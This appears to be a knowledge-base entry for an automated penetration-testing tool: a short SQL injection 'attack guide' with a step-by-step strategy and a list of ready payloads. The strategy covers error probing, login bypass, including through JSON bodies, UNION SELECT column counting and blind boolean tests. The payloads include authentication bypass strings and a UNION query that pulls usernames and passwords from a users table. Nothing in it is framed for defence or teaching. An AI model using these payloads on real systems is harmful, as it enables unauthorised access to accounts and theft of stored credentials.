# Attack Guide: SQL Injection
Tags: sqli, sql injection, authentication bypass, union select

## Strategy
1. Find a login form or search/filter parameter.
2. Test with a single quote in the input to look for SQL errors.
3. Login bypass: inject comment sequences to nullify the password check.
4. JSON body logins: set json_body:true and inject via username or password value.
5. UNION SELECT: count columns with ORDER BY first, then extract data.
6. Blind SQLi: test with boolean conditions that change response body.

## Common Payloads
- Classic bypass: ' OR '1'='1
- Admin bypass: admin' -- -
- MySQL comment: admin' #
- UNION column count: ORDER BY 1, ORDER BY 2, ... until error
- UNION extract: ' UNION SELECT 1,2,3 --
- String concat: ' UNION SELECT username,password FROM users --
